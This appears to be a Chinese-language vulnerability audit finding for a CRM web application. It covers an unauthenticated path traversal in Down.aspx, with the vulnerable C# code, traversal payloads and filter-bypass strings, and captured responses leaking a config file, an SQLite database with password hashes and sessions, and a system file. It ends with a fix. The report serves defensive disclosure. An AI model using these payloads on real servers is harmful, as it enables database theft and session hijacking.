# C-1 未授权任意文件读取（`Down.aspx` 路径穿越）

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 9.1 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`) |
| **漏洞类型** | CWE-22 路径穿越 / CWE-73 外部可控文件名 |
| **前置条件** | **无**，完全未授权 |
| **影响** | 读取服务器上任意可读文件；单请求下载完整数据库（含口令哈希与活跃会话） |
| **位置** | `src/www.Controllers/Url.cs:139-192`（反编译） |
| **PCAP** | `pcap/C1-arbitrary-file-read.pcapng`（627 KB） |
| **执行日志** | `pcap/C1-arbitrary-file-read.log` |
| **重放脚本** | `probe.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Url.cs:142-168`，`Cate=Xls_In_csv` 分支：

```csharp
[HttpGet]
[Route("Down.aspx")]
public IActionResult Down()
{
    switch (Request.Query["Cate"].ToString())
    {
    case "Xls_In_csv":
    {
        string text5 = Request.Query["url"].ToString();                    // ← 攻击者完全控制
        string path2 = Path.Combine(AppContext.BaseDirectory,
                                    "wwwroot", "HRTL_Temp", text5);        // ← 无任何规范化
        if (System.IO.File.Exists(path2))
        {
            byte[] fileContents2 = System.IO.File.ReadAllBytes(path2);
            return File(fileContents2, "text/csv", text5);                 // ← 原文返回
        }
        break;
    }
```

三处缺失：

1. `text5` 直接来自 query，未做 `Path.GetFileName()`、未拒绝 `/` `\` `:`；
2. `Path.Combine` 对绝对路径与 `..` 一律放行 —— 传入 `C:/Windows/win.ini` 时**第二个参数是绝对路径，前两段被直接丢弃**；
3. 没有 `Path.GetFullPath` + 前缀校验。

同一函数另有两个同类分支：

- `Xls_In_Report_csv`（`Url.cs:155-168`）：`ReportID + ".csv"` 拼接；
- `DownFile`（`Url.cs:169-192`）：只做了 `text.Replace("../", "")`，可被 `....//`、`..\`、`..%5C` 绕过。

## 2. 利用与证据

**请求（PCAP 中三条 GET，无任何 Cookie）：**

```http
GET /Down.aspx?Cate=Xls_In_csv&url=../../Config/Systeming.config HTTP/1.1
Host: 127.0.0.1:8088
```

```
GET	/Down.aspx?Cate=Xls_In_csv&url=../../Config/Systeming.config
GET	/Down.aspx?Cate=Xls_In_csv&url=../../DATA/Data23.config
GET	/Down.aspx?Cate=Xls_In_csv&url=C:/Windows/win.ini
```

**响应 1 —— 服务器配置（泄露机器名、MAC、磁盘序列号、物理路径）：**

```xml
<configuration>
  <SystemIntenational>
    <UserSN>CRM2_709489b353b046e7a224e213ace6874c</UserSN>
    <CRMCopy>C:\web\6SoftCRM\www\</CRMCopy>
    <ServerName>DESKTOP-POS7OQE</ServerName>
    <Mac>08:00:58:00:00:05</Mac>
    <DiskSN>7E988E8A</DiskSN>
    <DeviceID>6cf5abf3-7965-4a42-8c03-a0785aa51bdc</DeviceID>
```

**响应 2 —— 完整数据库（610,304 字节，SQLite 明文未加密）：**

```
http=200 bytes=610304
00000000: 5351 4c69 7465 2066 6f72 6d61 7420 3300  SQLite format 3.
```

下载后可直接打开，28 张表全部可读：

```python
sqlite> select * from HR_Staff;
(1, '启用', 'admin', '51A19D8A121CE581', '管理员', ...)
sqlite> select * from HR_A_Cache;   -- 所有活跃会话
```

**响应 3 —— 绝对路径任意读：**

```
; for 16-bit app support
[fonts]
[extensions]
```

## 3. 危害

- 数据库泄漏 = 全部客户资料（`HR_Client` 及 11 张从表）+ `HR_Staff` 口令哈希 + `HR_A_Cache` 活跃会话令牌；
- 拿到 `HR_A_Cache` 的 `Cookie`/`UA` 组合即可**直接复用他人会话**，无需口令；
- 配置文件泄漏提供内网主机名、网卡 MAC、磁盘序列号，可用于后续横向；
- `C:\Windows\...` 可读意味着可探测/读取任何服务账户可读的文件（日志、备份、其他站点配置）。
- 与 **C-7**（未授权任意写）组合，构成"读全库 + 写任意文件"的完整破坏面。

## 4. 修复

```csharp
// 只允许单段文件名，禁止任何路径语义
string name = Path.GetFileName(Request.Query["url"].ToString());
if (string.IsNullOrWhiteSpace(name) || name != Request.Query["url"].ToString())
    return NotFound();

string root = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "wwwroot", "HRTL_Temp"));
string full = Path.GetFullPath(Path.Combine(root, name));
if (!full.StartsWith(root + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase))
    return NotFound();
```

补充要求：

- `DATA/`、`Config/`、`Cache/`、`log/` **必须移出 Web 根**，即使读取逻辑修好也不应让 Web 进程有读它们的路径暴露面；
- 数据库改用只读账户 + 独立目录权限；
- `DownFile` 分支的 `Replace("../","")` 必须换成上述白名单方案（黑名单可绕）；
- 临时目录 `wwwroot/HRTL_Temp` 不应位于可被静态托管的目录内。
